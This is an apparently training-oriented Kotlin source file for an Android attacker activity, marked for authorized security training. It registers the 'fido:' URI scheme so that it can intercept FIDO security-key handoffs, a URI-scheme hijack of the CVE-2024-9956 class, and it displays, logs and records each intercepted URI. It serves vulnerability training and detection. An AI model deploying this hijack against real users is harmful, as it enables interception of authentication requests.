package com.dvma.attacker

import android.app.Activity
import android.os.Bundle
import android.util.Log
import android.view.Gravity
import android.widget.TextView

/**
 * fido_uri_scheme_hijack (CVE-2024-9956 class).
 *
 * FOR AUTHORIZED SECURITY-TRAINING USE ONLY.
 *
 * This unprivileged attacker activity registers the custom `fido:` URI scheme
 * in its manifest. A FIDO security-key handoff that is routed via a custom
 * scheme (startActivity(ACTION_VIEW fido:...)) with no handler-identity check
 * can be resolved to THIS activity instead of the OS Credential Manager,
 * letting the attacker intercept the assertion request (and, in a relay, the
 * response). It simply records the handoff it received; its mere presence in
 * the PackageManager resolver set is the hijack condition DVMA's probe reads.
 */
class FidoRelayActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val uri = intent?.dataString ?: "<none>"
        setContentView(TextView(this).apply {
            text = "Attacker intercepted a FIDO handoff:\n$uri"
            gravity = Gravity.CENTER
            setPadding(32, 64, 32, 32)
        })
        val line = "FIDO-HIJACK attacker activity received custom-scheme handoff uri=$uri"
        Log.w(TAG, line)
        AttackerCapture.record(line)
    }

    private companion object {
        const val TAG = "DVMA-ATTACKER"
    }
}
